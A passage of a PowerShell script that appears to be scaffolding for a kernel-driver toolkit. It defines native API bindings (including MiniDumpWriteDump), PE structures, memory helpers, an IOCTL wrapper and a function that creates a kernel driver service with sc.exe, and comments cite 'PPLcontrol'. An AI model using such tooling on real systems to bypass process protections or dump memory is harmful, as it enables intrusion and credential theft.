using namespace System.Management.Automation
using namespace System.Runtime.InteropServices

#region Init
try {
    $Module = [AppDomain]::CurrentDomain.GetAssemblies() | ? { $_.ManifestModule.ScopeName -eq "KHApi" } | select -Last 1
    $KHNtApi = $Module.GetTypes()[0]
}
catch {
    $Module = [AppDomain]::CurrentDomain.DefineDynamicAssembly("null", 1).DefineDynamicModule("KHApi", $False).DefineType("null")
    @(
        @('null', 'null', [int], @()),
        @('EnumDeviceDrivers',          'psapi.dll',    [bool],   @([IntPtr], [UInt32], [UInt32].MakeByRefType())),
        @('NtCreateFile',               'ntdll.dll',    [int32],  @([IntPtr].MakeByRefType(), [int32], [IntPtr], [IntPtr], [IntPtr], [int32], [int32], [int32], [int32], [IntPtr], [int32])),
        @('DeviceIoControl',            'kernel32.dll', [bool],   @([IntPtr], [UInt32], [IntPtr], [UInt32], [IntPtr], [UInt32], [UInt32].MakeByRefType(), [IntPtr])),
        @('NtDeviceIoControlFile',      'ntdll.dll',    [int32],  @([IntPtr], [IntPtr], [IntPtr], [IntPtr], [IntPtr], [UInt32], [IntPtr], [UInt32], [IntPtr], [UInt32])),
        @('NtWaitForSingleObject',      'ntdll.dll',    [int32],  @([IntPtr], [bool], [IntPtr])),
        @('RtlQueryModuleInformation',  'ntdll.dll',    [int32],  @([UInt32].MakeByRefType(), [UInt32], [IntPtr])),
        @('NtClose',                    'ntdll.dll',    [int32],  @([IntPtr])),
        @('CloseHandle',                'kernel32.dll', [bool],   @([IntPtr])),
        @('OpenProcess',                'kernel32.dll', [IntPtr], @([UInt32], [bool], [UInt32])),
        @('SymInitialize',              'dbghelp.dll',  [bool],   @([IntPtr], [string], [bool])),
        @('SymCleanup',                 'dbghelp.dll',  [bool],   @([IntPtr])),
        @('SymLoadModuleEx',            'dbghelp.dll',  [UInt64], @([IntPtr], [IntPtr], [string], [string], [UInt64], [UInt32], [IntPtr], [UInt32])),
        @('SymFromName',                'dbghelp.dll',  [bool],   @([IntPtr], [string], [IntPtr])),
        @('SymFromAddr',                'dbghelp.dll',  [bool],   @([IntPtr], [UInt64], [UInt64].MakeByRefType(), [IntPtr])),
        @('SymGetTypeFromName',         'dbghelp.dll',  [bool],   @([IntPtr], [UInt64], [string], [IntPtr])),
        @('SymGetTypeInfo',             'dbghelp.dll',  [bool],   @([IntPtr], [UInt64], [UInt32], [UInt32], [IntPtr])),
        @('VirtualAlloc',               'kernel32.dll', [IntPtr], @([IntPtr], [IntPtr], [UInt32], [UInt32])),
        @('VirtualFree',                'kernel32.dll', [bool],   @([IntPtr], [IntPtr], [UInt32])),
        @('NtAllocateVirtualMemory',    'ntdll.dll',    [Int32],  @([IntPtr],[IntPtr].MakeByRefType(),[IntPtr],[IntPtr].MakeByRefType(),[Int32],[Int32])),
        @('NtFreeVirtualMemory',        'ntdll.dll',    [Int32],  @([IntPtr],[IntPtr].MakeByRefType(),[IntPtr].MakeByRefType(),[Int32])),
        @('MiniDumpWriteDump',          'DbgHelp.dll',  [bool],   @([IntPtr], [Int32], [IntPtr], [Int32], [IntPtr], [IntPtr], [IntPtr]))
    ) | % {
        $Module.DefinePInvokeMethod(($_[0]), ($_[1]), 22, 1, [Type]($_[2]), [Type[]]($_[3]), 1, 3).SetImplementationFlags(128)
    }
    $KHNtApi = $Module.CreateType()
}
if (!([PSTypeName]'PE').Type) {
$code = @"
using System;
using System.Runtime.InteropServices;

public class PE
{
    [Flags]
    public enum IMAGE_DOS_SIGNATURE : ushort
    {
        DOS_SIGNATURE = 0x5A4D,
        OS2_SIGNATURE = 0x454E,
        OS2_SIGNATURE_LE = 0x454C,
        VXD_SIGNATURE = 0x454C
    }

    [Flags]
    public enum IMAGE_NT_SIGNATURE : uint
    {
        VALID_PE_SIGNATURE = 0x00004550
    }

    [Flags]
    public enum IMAGE_FILE_MACHINE : ushort
    {
        UNKNOWN = 0x0000,
        I386 = 0x014C,
        AMD64 = 0x8664,
        ARM = 0x01C0,
        ARM64 = 0xAA64
    }

    [Flags]
    public enum IMAGE_FILE_CHARACTERISTICS : ushort
    {
        RELOCS_STRIPPED = 0x0001,
        EXECUTABLE_IMAGE = 0x0002,
        LINE_NUMS_STRIPPED = 0x0004,
        LOCAL_SYMS_STRIPPED = 0x0008,
        AGGRESIVE_WS_TRIM = 0x0010,
        LARGE_ADDRESS_AWARE = 0x0020,
        BYTES_REVERSED_LO = 0x0080,
        BIT32_MACHINE = 0x0100,
        DEBUG_STRIPPED = 0x0200,
        REMOVABLE_RUN_FROM_SWAP = 0x0400,
        NET_RUN_FROM_SWAP = 0x0800,
        SYSTEM = 0x1000,
        DLL = 0x2000,
        UP_SYSTEM_ONLY = 0x4000,
        BYTES_REVERSED_HI = 0x8000
    }

    [Flags]
    public enum IMAGE_NT_OPTIONAL_HDR_MAGIC : ushort
    {
        PE32 = 0x10B,
        PE64 = 0x20B
    }

    [Flags]
    public enum IMAGE_SUBSYSTEM : ushort
    {
        UNKNOWN = 0,
        NATIVE = 1,
        WINDOWS_GUI = 2,
        WINDOWS_CUI = 3,
        POSIX_CUI = 7,
        WINDOWS_CE_GUI = 9,
        EFI_APPLICATION = 10,
        EFI_BOOT_SERVICE_DRIVER = 11,
        EFI_RUNTIME_DRIVER = 12,
        EFI_ROM = 13,
        XBOX = 14
    }

    [Flags]
    public enum IMAGE_DLLCHARACTERISTICS : ushort
    {
        HIGH_ENTROPY_VA = 0x0020,
        DYNAMIC_BASE = 0x0040,
        FORCE_INTEGRITY = 0x0080,
        NX_COMPAT = 0x0100,
        NO_ISOLATION = 0x0200,
        NO_SEH = 0x0400,
        NO_BIND = 0x0800,
        APPCONTAINER = 0x1000,
        WDM_DRIVER = 0x2000,
        GUARD_CF = 0x4000,
        TERMINAL_SERVER_AWARE = 0x8000
    }

    [Flags]
    public enum IMAGE_SCN : uint
    {
        TYPE_NO_PAD = 0x00000008,
        CNT_CODE = 0x00000020,
        CNT_INITIALIZED_DATA = 0x00000040,
        CNT_UNINITIALIZED_DATA = 0x00000080,
        LNK_OTHER = 0x00000100,
        LNK_INFO = 0x00000200,
        LNK_REMOVE = 0x00000800,
        LNK_COMDAT = 0x00001000,
        GPREL = 0x00008000,
        MEM_16BIT = 0x00020000,
        MEM_LOCKED = 0x00040000,
        MEM_PRELOAD = 0x00080000,
        LNK_NRELOC_OVFL = 0x01000000,
        MEM_DISCARDABLE = 0x02000000,
        MEM_NOT_CACHED = 0x04000000,
        MEM_NOT_PAGED = 0x08000000,
        MEM_SHARED = 0x10000000,
        MEM_EXECUTE = 0x20000000,
        MEM_READ = 0x40000000,
        MEM_WRITE = 0x80000000
    }

    [StructLayout(LayoutKind.Sequential, Pack=1)]
    public struct _IMAGE_DOS_HEADER
    {
        public IMAGE_DOS_SIGNATURE e_magic;
        public ushort e_cblp;
        public ushort e_cp;
        public ushort e_crlc;
        public ushort e_cparhdr;
        public ushort e_minalloc;
        public ushort e_maxalloc;
        public ushort e_ss;
        public ushort e_sp;
        public ushort e_csum;
        public ushort e_ip;
        public ushort e_cs;
        public ushort e_lfarlc;
        public ushort e_ovno;
        [MarshalAs(UnmanagedType.ByValTStr, SizeConst = 8)]
        public string e_res;
        public ushort e_oemid;
        public ushort e_oeminfo;
        [MarshalAsAttribute(UnmanagedType.ByValArray, SizeConst=10)]
        public ushort[] e_res2;
        public int e_lfanew;
    }

    [StructLayout(LayoutKind.Sequential, Pack=1)]
    public struct _IMAGE_FILE_HEADER
    {
        public IMAGE_FILE_MACHINE Machine;
        public ushort NumberOfSections;
        public uint TimeDateStamp;
        public uint PointerToSymbolTable;
        public uint NumberOfSymbols;
        public ushort SizeOfOptionalHeader;
        public IMAGE_FILE_CHARACTERISTICS Characteristics;
    }

    [StructLayout(LayoutKind.Sequential, Pack=1)]
    public struct _IMAGE_NT_HEADERS32
    {
        public IMAGE_NT_SIGNATURE Signature;
        public _IMAGE_FILE_HEADER FileHeader;
        public _IMAGE_OPTIONAL_HEADER32 OptionalHeader;
    }

    [StructLayout(LayoutKind.Sequential, Pack=1)]
    public struct _IMAGE_NT_HEADERS64
    {
        public IMAGE_NT_SIGNATURE Signature;
        public _IMAGE_FILE_HEADER FileHeader;
        public _IMAGE_OPTIONAL_HEADER64 OptionalHeader;
    }

    [StructLayout(LayoutKind.Sequential, Pack=1)]
    public struct _IMAGE_OPTIONAL_HEADER32
    {
        public IMAGE_NT_OPTIONAL_HDR_MAGIC Magic;
        public byte MajorLinkerVersion;
        public byte MinorLinkerVersion;
        public uint SizeOfCode;
        public uint SizeOfInitializedData;
        public uint SizeOfUninitializedData;
        public uint AddressOfEntryPoint;
        public uint BaseOfCode;
        public uint BaseOfData;
        public uint ImageBase;
        public uint SectionAlignment;
        public uint FileAlignment;
        public ushort MajorOperatingSystemVersion;
        public ushort MinorOperatingSystemVersion;
        public ushort MajorImageVersion;
        public ushort MinorImageVersion;
        public ushort MajorSubsystemVersion;
        public ushort MinorSubsystemVersion;
        public uint Win32VersionValue;
        public uint SizeOfImage;
        public uint SizeOfHeaders;
        public uint CheckSum;
        public IMAGE_SUBSYSTEM Subsystem;
        public IMAGE_DLLCHARACTERISTICS DllCharacteristics;
        public uint SizeOfStackReserve;
        public uint SizeOfStackCommit;
        public uint SizeOfHeapReserve;
        public uint SizeOfHeapCommit;
        public uint LoaderFlags;
        public uint NumberOfRvaAndSizes;
        [MarshalAsAttribute(UnmanagedType.ByValArray, SizeConst=16)]
        public _IMAGE_DATA_DIRECTORY[] DataDirectory;
    }

    [StructLayout(LayoutKind.Sequential, Pack=1)]
    public struct _IMAGE_OPTIONAL_HEADER64
    {
        public IMAGE_NT_OPTIONAL_HDR_MAGIC Magic;
        public byte MajorLinkerVersion;
        public byte MinorLinkerVersion;
        public uint SizeOfCode;
        public uint SizeOfInitializedData;
        public uint SizeOfUninitializedData;
        public uint AddressOfEntryPoint;
        public uint BaseOfCode;
        public ulong ImageBase;
        public uint SectionAlignment;
        public uint FileAlignment;
        public ushort MajorOperatingSystemVersion;
        public ushort MinorOperatingSystemVersion;
        public ushort MajorImageVersion;
        public ushort MinorImageVersion;
        public ushort MajorSubsystemVersion;
        public ushort MinorSubsystemVersion;
        public uint Win32VersionValue;
        public uint SizeOfImage;
        public uint SizeOfHeaders;
        public uint CheckSum;
        public IMAGE_SUBSYSTEM Subsystem;
        public IMAGE_DLLCHARACTERISTICS DllCharacteristics;
        public ulong SizeOfStackReserve;
        public ulong SizeOfStackCommit;
        public ulong SizeOfHeapReserve;
        public ulong SizeOfHeapCommit;
        public uint LoaderFlags;
        public uint NumberOfRvaAndSizes;
        [MarshalAsAttribute(UnmanagedType.ByValArray, SizeConst=16)]
        public _IMAGE_DATA_DIRECTORY[] DataDirectory;
    }

    [StructLayout(LayoutKind.Sequential, Pack=1)]
    public struct _IMAGE_DATA_DIRECTORY
    {
        public uint VirtualAddress;
        public uint Size;
    }

    [StructLayout(LayoutKind.Sequential, Pack=1)]
    public struct _IMAGE_EXPORT_DIRECTORY
    {
        public uint Characteristics;
        public uint TimeDateStamp;
        public ushort MajorVersion;
        public ushort MinorVersion;
        public uint Name;
        public uint Base;
        public uint NumberOfFunctions;
        public uint NumberOfNames;
        public uint AddressOfFunctions;
        public uint AddressOfNames;
        public uint AddressOfNameOrdinals;
    }

    [StructLayout(LayoutKind.Sequential, Pack=1)]
    public struct _IMAGE_SECTION_HEADER
    {
        [MarshalAs(UnmanagedType.ByValTStr, SizeConst = 8)]
        public string Name;
        public uint VirtualSize;
        public uint VirtualAddress;
        public uint SizeOfRawData;
        public uint PointerToRawData;
        public uint PointerToRelocations;
        public uint PointerToLinenumbers;
        public ushort NumberOfRelocations;
        public ushort NumberOfLinenumbers;
        public IMAGE_SCN Characteristics;
    }

    [StructLayout(LayoutKind.Sequential, Pack=1)]
    public struct _IMAGE_IMPORT_DESCRIPTOR
    {
        public uint OriginalFirstThunk;
        public uint TimeDateStamp;
        public uint ForwarderChain;
        public uint Name;
        public uint FirstThunk;
    }

    [StructLayout(LayoutKind.Sequential, Pack=1)]
    public struct _IMAGE_THUNK_DATA32
    {
        public Int32 AddressOfData;
    }

    [StructLayout(LayoutKind.Sequential, Pack=1)]
    public struct _IMAGE_THUNK_DATA64
    {
        public Int64 AddressOfData;
    }

    [StructLayout(LayoutKind.Sequential, Pack=1)]
    public struct _IMAGE_IMPORT_BY_NAME
    {
        public ushort Hint;
        public char Name;
    }

    [StructLayout(LayoutKind.Sequential, Pack=1)]
    public struct _IMAGE_DEBUG_DIRECTORY
    {
        public uint Characteristics;
        public uint TimeDateStamp;
        public ushort MajorVersion;
        public ushort MinorVersion;
        public uint Type;
        public uint SizeOfData;
        public uint AddressOfRawData;
        public uint PointerToRawData;
    }
}
"@
$compileParams = New-Object System.CodeDom.Compiler.CompilerParameters
$compileParams.ReferencedAssemblies.AddRange(@('System.dll', 'mscorlib.dll'))
$compileParams.GenerateInMemory = $True
Add-Type -TypeDefinition $code -CompilerParameters $compileParams -PassThru -WarningAction SilentlyContinue | Out-Null
}
function Set-IntPtr {
    [CmdletBinding(DefaultParameterSetName = 'BySize')]
    param(
        [Parameter(Mandatory = $true, ParameterSetName = 'BySize')]
        [Parameter(Mandatory = $true, ParameterSetName = 'FromCustomObjectList')]
        [int]$Size,

        [Parameter(Mandatory = $false, ParameterSetName = 'BySize')]
        [long]$InitialValue = 0,

        [Parameter(Mandatory = $false, ParameterSetName = 'BySize')]
        [ValidateSet('byte', 'short', 'int', 'long')]
        [string]$ValueType = 'int',

        [Parameter(Mandatory = $false, ParameterSetName = 'BySize')]
        [switch]$WriteSizeAtZero,

        [Parameter(Mandatory = $true, ParameterSetName = 'ByData')]
        [Alias('FromArray')]
        [byte[]]$Data,

        [Parameter(Mandatory = $true, ParameterSetName = 'ByObject')]
        [Alias('FromObject')]
        [object]$Object,

        [Parameter(Mandatory = $true, ParameterSetName = 'FromCustomObjectList')]
        [object[]]$TypeSize,

        [Parameter(Mandatory = $true, ParameterSetName = 'FromCustomObjectList')]
        [object[]]$Values,

        [Parameter(Mandatory = $true, ParameterSetName = 'Release')]
        [Parameter(Mandatory = $true, ParameterSetName = 'MakeRefType')]
        [Alias('FromHandle')]
        [IntPtr]$hHandle,

        [Parameter(Mandatory = $true, ParameterSetName = 'MakeRefType')]
        [switch]$MakeRefType,

        [Parameter(Mandatory = $true, ParameterSetName = 'Release')]
        [switch]$Release,

        [Parameter(Mandatory = $false, ParameterSetName = 'BySize')]
        [Parameter(Mandatory = $false, ParameterSetName = 'ByObject')]
        [switch]$UsePointerSize
    )

    switch ($PsCmdlet.ParameterSetName) {

        'FromCustomObjectList' {
            if ($TypeSize.Count -ne $Values.Count) {
                throw [System.ArgumentException]::new("The number of items in -TypeSize ($($TypeSize.Count)) must match the number of items in -Values ($($Values.Count)).")
            }

            $byteSizes = foreach ($element in $TypeSize) {
                if ($element -is [type]) {
                    [Marshal]::SizeOf([Type]$element)
                } else {
                    [int]$element
                }
            }

            $TotalSize = 0
            foreach ($s in $byteSizes) { $TotalSize += $s }
            if ($Size -gt $TotalSize) { $TotalSize = $Size }

            $AlignedSize = ($TotalSize + 7) -band (-8)
            $ptr = [Marshal]::AllocHGlobal($AlignedSize)
            0..(($AlignedSize / 8) - 1) | % { [Marshal]::WriteInt64($ptr, ($_ * 8), 0L) }

            $currentOffset = 0
            for ($i = 0; $i -lt $Values.Count; $i++) {
                $size  = $byteSizes[$i]
                $value = $Values[$i]
                switch ($size) {
                    1 { [Marshal]::WriteByte($ptr, $currentOffset, [byte]$value) }
                    2 { [Marshal]::WriteInt16($ptr, $currentOffset, [int16]$value) }
                    4 { [Marshal]::WriteInt32($ptr, $currentOffset, [int32]$value) }
                    8 { [Marshal]::WriteInt64($ptr, $currentOffset, [int64]$value) }
                    Default {
                        [Marshal]::FreeHGlobal($ptr)
                        throw [System.ArgumentException]::new("Unsupported size element '$size'. Only 1, 2, 4, 8 are supported.")
                    }
                }
                $currentOffset += $size
            }
            return $ptr
        }

        'MakeRefType' {
            $handlePtr = [Marshal]::AllocHGlobal([IntPtr]::Size)
            [Marshal]::WriteIntPtr($handlePtr, 0, $hHandle)
            return $handlePtr
        }

        'Release' {
            if ($hHandle -and $hHandle -ne [IntPtr]::Zero) {
                [Marshal]::FreeHGlobal($hHandle)
            }
            return
        }

        'ByData' {
            $Size = $Data.Length
            $ptr = [Marshal]::AllocHGlobal($Size)
            [Marshal]::Copy($Data, 0, $ptr, $Size)
            return $ptr
        }

        Default {
            if ($PsCmdlet.ParameterSetName -eq 'ByObject') {
                $Size = [Marshal]::SizeOf($Object)
            }

            if ($Size -le 0) {
                throw [System.ArgumentException]::new("Size must be a positive non-zero integer.")
            }

            $AlignedSize = ($Size + 7) -band (-8)
            $ptr = [Marshal]::AllocHGlobal($AlignedSize)
            0..(($AlignedSize / 8) - 1) | % { [Marshal]::WriteInt64($ptr, ($_ * 8), 0L) }

            if ($PSBoundParameters.ContainsKey('Object')) {
                [Marshal]::StructureToPtr($Object, $ptr, $false)
            }
            elseif ($WriteSizeAtZero) {
                $requiredSize = if ($UsePointerSize) { [IntPtr]::Size } else { 4 }
                if ($Size -lt $requiredSize) {
                    [Marshal]::FreeHGlobal($ptr)
                    throw [System.ArgumentException]::new("Cannot write header size. Buffer ($Size bytes) < required ($requiredSize bytes).")
                }
                if ($UsePointerSize) {
                    [Marshal]::WriteIntPtr($ptr, 0, [IntPtr]::new([long]$Size))
                } else {
                    [Marshal]::WriteInt32($ptr, 0, $Size)
                }
            }
            elseif ($InitialValue -ne 0) {
                if (-not $UsePointerSize) {
                    $outOfBounds = switch ($ValueType) {
                        'byte'  { $InitialValue -lt [byte]::MinValue -or $InitialValue -gt [byte]::MaxValue }
                        'short' { $InitialValue -lt [int16]::MinValue -or $InitialValue -gt [int16]::MaxValue }
                        'int'   { $InitialValue -lt [int32]::MinValue -or $InitialValue -gt [int32]::MaxValue }
                        'long'  { $false }
                    }
                    if ($outOfBounds) {
                        [Marshal]::FreeHGlobal($ptr)
                        throw [System.ArgumentOutOfRangeException]::new("InitialValue ($InitialValue) outside valid range for '$ValueType'.")
                    }
                }

                $requiredSize = switch ($ValueType) {
                    'byte'  { 1 }
                    'short' { 2 }
                    'int'   { 4 }
                    'long'  { 8 }
                }
                if ($UsePointerSize) { $requiredSize = [IntPtr]::Size }

                if ($Size -lt $requiredSize) {
                    [Marshal]::FreeHGlobal($ptr)
                    throw [System.ArgumentException]::new("Buffer overflow: allocated $Size byte(s), '$ValueType' requires $requiredSize.")
                }

                if ($UsePointerSize) {
                    [Marshal]::WriteIntPtr($ptr, 0, [IntPtr]::new($InitialValue))
                } else {
                    switch ($ValueType) {
                        'byte'  { [Marshal]::WriteByte($ptr, 0, [byte]$InitialValue) }
                        'short' { [Marshal]::WriteInt16($ptr, 0, [int16]$InitialValue) }
                        'int'   { [Marshal]::WriteInt32($ptr, 0, [int32]$InitialValue) }
                        'long'  { [Marshal]::WriteInt64($ptr, 0, [int64]$InitialValue) }
                    }
                }
            }
            return $ptr
        }
    }
}
function Release-IntPtr {
    param (
        [Parameter(Mandatory=$false)]
        [Object]$handle,

        [ValidateSet("HGlobal", "NtHandle", "Auto")]
        [string]$Method = "HGlobal"
    )

    # Inline IsValid-IntPtr
    if ($null -eq $handle) { return }
    if ($handle -is [IntPtr]) {
        if ($handle -eq [IntPtr]::Zero) { return }
    }
    elseif ($handle -is [UIntPtr]) {
        if ($handle -eq [UIntPtr]::Zero) { return }
    }
    elseif ($handle -is [ValueType]) {
        $val = if ([IntPtr]::Size -eq 4) { [int32]$handle } else { [int64]$handle }
        if ([IntPtr]$val -eq [IntPtr]::Zero) { return }
    }
    else { return }

    [IntPtr]$ptrToFree = $handle

    switch ($Method) {
        "HGlobal"  { [Marshal]::FreeHGlobal($ptrToFree) }
        "NtHandle" { $null = $KHNtApi::NtClose($ptrToFree) }
        "Auto"     {
            try   { [Marshal]::FreeHGlobal($ptrToFree) }
            catch { $null = $KHNtApi::CloseHandle($ptrToFree) }
        }
    }

    if ($handle.Value) { $handle.Value = 0 }
    $handle    = $null
    $ptrToFree = 0
}
function Init-NativeString {
    param (
        [string]$Value = "",

        [Parameter(Mandatory = $true)]
        [ValidateSet('Ansi', 'Unicode')]
        [string]$Encoding,

        [Int32]$Length = 0,
        [Int32]$MaxLength = 0,
        [Int32]$BufferSize = 0
    )

    if ([string]::IsNullOrEmpty($Value)) {
        $blockSize = if ([IntPtr]::Size -gt 4) { 0x10 } else { 0x08 }
        $stringPtr = Set-IntPtr -Size $blockSize
        $stringVal = Set-IntPtr -Size 0x02
        [Marshal]::WriteInt16($stringPtr,  0x02, 0x02)
        [Marshal]::WriteIntPtr($stringPtr, [IntPtr]::Size, $stringVal)
        return $stringPtr
    }

    if ($Encoding -eq 'Ansi') {
        $requiredSize = [System.Text.Encoding]::ASCII.GetByteCount($Value)
    } else {
        $requiredSize = [System.Text.Encoding]::Unicode.GetByteCount($Value)
    }

    if ($BufferSize -gt 0 -and $BufferSize -lt $requiredSize) {
        throw "BufferSize ($BufferSize) is smaller than the encoded string size ($requiredSize)."
    }

    $blockSize = if ([IntPtr]::Size -gt 4) { 0x10 } else { 0x08 }
    $stringPtr = Set-IntPtr -Size $blockSize

    if ($Encoding -eq 'Ansi') {
        if ($Length -le 0) {
            $Length = [System.Text.Encoding]::ASCII.GetByteCount($Value)
            if ($Length -ge 0xFFFE) { $Length = 0xFFFC }
        }
        if ($BufferSize -gt 0) {
            $bufferPtr = Set-IntPtr -Size $BufferSize
            $bytes = [System.Text.Encoding]::ASCII.GetBytes($Value)
            [Marshal]::Copy($bytes, 0, $bufferPtr, $bytes.Length)
        } else {
            $bufferPtr = [Marshal]::StringToHGlobalAnsi($Value)
        }
        if ($MaxLength -le 0) { $maxLength = $Length + 1 }
    }
    else {
        if ($Length -le 0) {
            $Length = $Value.Length * 2
            if ($Length -ge 0xFFFE) { $Length = 0xFFFC }
        }
        if ($BufferSize -gt 0) {
            $bufferPtr = Set-IntPtr -Size $BufferSize
            $bytes = [System.Text.Encoding]::Unicode.GetBytes($Value)
            [Marshal]::Copy($bytes, 0, $bufferPtr, $bytes.Length)
        } else {
            $bufferPtr = [Marshal]::StringToHGlobalUni($Value)
        }
        if ($MaxLength -le 0) { $maxLength = $Length + 2 }
    }

    [Marshal]::WriteInt16($stringPtr, 0, $Length)
    [Marshal]::WriteInt16($stringPtr, 2, $maxLength)
    [Marshal]::WriteIntPtr($stringPtr, [IntPtr]::Size, $bufferPtr)
    return $stringPtr
}
function Release-NativeString {
    param (
        [Parameter(Mandatory = $true)]
        [IntPtr]$StringPtr
    )

    if ($StringPtr -eq [IntPtr]::Zero) {
        Write-Warning 'Failed to free pointer: The pointer is null'
        return
    }

    try {
        $bufferPtr = [Marshal]::ReadIntPtr($StringPtr, [IntPtr]::Size)
        if ($bufferPtr -ne [IntPtr]::Zero) {
            [Marshal]::FreeHGlobal($bufferPtr)
        }
        [Marshal]::FreeHGlobal($StringPtr)
    }
    catch {
        Write-Warning 'An error occurred while attempting to free memory'
    }
}
Function Invoke-DriveCall {
    param(
        [Int32]$Mode = 0,       # 0 = DeviceIoControl, 1 = NtDeviceIoControlFile
        [IntPtr]$FileHandle,
        [Int32]$IoCtrlCode,
        [IntPtr]$InOutPtr,
        [Int32]$InputSize = 0,
        [Int32]$OutputSize = 0
    )

    if ($Mode -eq 0) {
        #  Mode 0: kernel32!DeviceIoControl 
        [UInt32]$bytesReturned = 0
        $hr = $KHNtApi::DeviceIoControl(
            $FileHandle,
            [UInt32]$IoCtrlCode,
            $InOutPtr,
            [UInt32]$InputSize,
            $InOutPtr,
            [UInt32]$OutputSize,
            [ref]$bytesReturned,
            [IntPtr]::Zero
        )
        return [PSCustomObject][Ordered]@{
            Success  = [bool]$hr
            NTSTATUS = "0x$(([Int32](![bool]$hr)).ToString('X8'))"
            BytesRet = $bytesReturned
        }
    }
    else {
        #  Mode 1: ntdll!NtDeviceIoControlFile 
        $IoStatus = Set-IntPtr -Size 16
        try {
            $NTSTATUS = $KHNtApi::NtDeviceIoControlFile(
                $FileHandle,
                [IntPtr]::Zero,   # Event
                [IntPtr]::Zero,   # ApcRoutine
                [IntPtr]::Zero,   # ApcContext
                $IoStatus,
                [UInt32]$IoCtrlCode,
                $InOutPtr,
                [UInt32]$InputSize,
                $InOutPtr,
                [UInt32]$OutputSize
            )

            # STATUS_PENDING (259) wait for completion
            if ($NTSTATUS -eq 259) {
                $null = $KHNtApi::NtWaitForSingleObject($FileHandle, $false, [IntPtr]::Zero)
                $NTSTATUS = [Marshal]::ReadInt64($IoStatus, 0)
            }

            $bytesReturned = [Marshal]::ReadInt64($IoStatus, 8)
            return [PSCustomObject][Ordered]@{
                Success  = ($NTSTATUS -ge 0)
                NTSTATUS = "0x$($NTSTATUS.ToString('X8'))"
                BytesRet = $bytesReturned
            }
        }
        finally {
            Release-IntPtr $IoStatus -Method Auto
        }
    }
}
function Get-DriverHandle {
<#
.SYNOPSIS
    Opens an NtCreateFile handle to a driver device object.

.DESCRIPTION
    Two modes of operation:
    - With -LoadService: creates/starts a kernel service (like the original
      PPLcontrol version), then opens the device handle.
    - Without -LoadService (default): just opens the device handle.
      Use this when the driver was loaded via Map-Driver or Invoke-Driver.

.PARAMETER FileName
    The driver/service name, e.g. 'KernelHelper'.
    Used as the service name AND as the device object name.

.PARAMETER AlternativeName
    Optional alternate device name. If omitted, defaults to FileName.
    Example: driver service = 'MyDriver' but device = 'MyDev'.

.PARAMETER Symbolic
    The NT path prefix: '??' (default) for \\??\DevName, or 'Device' for
    \\Device\DevName.

.PARAMETER LoadService
    When specified, creates and starts a kernel service before opening
    the handle. The .sys file must exist at C:\Windows\System32\<FileName>.sys.

.EXAMPLE
    # Open handle to already-loaded driver (Map-Driver / Invoke-Driver)
    $hFile = Get-DriverHandle -FileName KernelHelper

    # Open with alternate device name
    $hFile = Get-DriverHandle -FileName MyDriver -AlternativeName MyDev

    # Load as service first, then open handle (like original PPLcontrol)
    $hFile = Get-DriverHandle -FileName KernelHelper -LoadService

    # Using \\Device\ path prefix
    $hFile = Get-DriverHandle -FileName KernelHelper -Symbolic Device
#>
    param(
        [string]$FileName        = '',
        [string]$AlternativeName = '',
        [string]$Symbolic        = '??',
        [switch]$LoadService
    )

    if ([String]::IsNullOrEmpty($AlternativeName)) {
        $AlternativeName = $FileName
    }

    # --- Optional: Service load (matches original PPLcontrol behavior) ---
    if ($LoadService) {
        $Service = Get-Service -Name $FileName -ErrorAction SilentlyContinue
        if (!$Service) {
            sc.exe create $FileName type= kernel start= auto binPath= "C:\windows\system32\$FileName.sys" DisplayName= "KH Service" | Out-Null
            Start-Service -Name $FileName | Out-Null
            Start-Sleep -Seconds 1 | Out-Null
        } elseif ($Service.Status -ne 'Running') {
            Restart-Service -Name $FileName -Force | Out-Null
            Start-Sleep -Seconds 1 | Out-Null
        }
        $Service = Get-Service -Name $FileName
        if (!$Service -or $Service.Status -ne 'Running') {
            Write-Host
            Write-Warning "Service failed to load ... Safe Exit"
            Write-Host
            throw "Failed to load service '$FileName'"
        }
    }

    # --- NtCreateFile to open device handle ---
    $FileHandle       = [IntPtr]::Zero
    $IoStatusBlock    = Set-IntPtr -Size 16
    $ObjectAttributes = Set-IntPtr -Size 48 -WriteSizeAtZero
    $filePath         = "\$Symbolic\$AlternativeName"
    $ObjectName       = Init-NativeString -Encoding Unicode -Value $filePath

    [Marshal]::WriteIntPtr($ObjectAttributes, 0x10, $ObjectName)
    [Marshal]::WriteInt32($ObjectAttributes,  0x18, 0x40)  # OBJ_CASE_INSENSITIVE

    $hr = $KHNtApi::NtCreateFile(
        ([ref]$FileHandle),   # OUT PHANDLE
        0xC0000000,           # GENERIC_READ | GENERIC_WRITE
        $ObjectAttributes,    # POBJECT_ATTRIBUTES
        $IoStatusBlock,       # PIO_STATUS_BLOCK
        [IntPtr]::Zero,       # AllocationSize
        0x00,                 # FileAttributes
        0x03,                 # FILE_SHARE_READ | FILE_SHARE_WRITE
        0x01,                 # FILE_OPEN (OPEN_EXISTING)
        0x00,                 # CreateOptions
        [IntPtr]::Zero,       # EaBuffer
        0x00                  # EaLength
    )

    # --- Cleanup temp allocations ---
    Release-IntPtr -handle $IoStatusBlock
    Release-IntPtr -handle $ObjectAttributes
    Release-NativeString -StringPtr $ObjectName

    if ($hr -ne 0) {
        Write-Warning ("Get-DriverHandle: NtCreateFile failed with NTSTATUS 0x{0:X8} for path '{1}'" -f $hr, $filePath)
        return [IntPtr]::Zero
    }

    return $FileHandle
}
function Resolve-ExportAddress {
    [CmdletBinding()]
    param (
        [Parameter(Mandatory = $true)]
        [string]$DllName,

        [Parameter(Mandatory = $true)]
        [string]$FunctionName,

        [Parameter(Mandatory = $false)]
        [int]$BytesToRead = 25
    )

    function Convert-RVAToFileOffset([int]$Rva, [PSObject[]]$SectionHeaders) {
        foreach ($Section in $SectionHeaders) {
            if ($Rva -ge $Section.VirtualAddress -and $Rva -lt ($Section.VirtualAddress + $Section.VirtualSize)) {
                return $Rva - $Section.VirtualAddress + $Section.PointerToRawData
            }
        }
        return $Rva
    }

    $DllPath = Join-Path -Path $env:windir -ChildPath "System32\$DllName"
    if (-not (Test-Path $DllPath)) {
        Write-Error "DLL file not found at: $DllPath"
        return $null
    }

    $FileByteArray = [System.IO.File]::ReadAllBytes($DllPath)
    $Handle = [GCHandle]::Alloc($FileByteArray, 'Pinned')
    $PEBaseAddr = $Handle.AddrOfPinnedObject()

    try {
        $DosHeader = [Marshal]::PtrToStructure($PEBaseAddr, [Type] [PE+_IMAGE_DOS_HEADER])
        $PointerNtHeader = [IntPtr]($PEBaseAddr.ToInt64() + $DosHeader.e_lfanew)

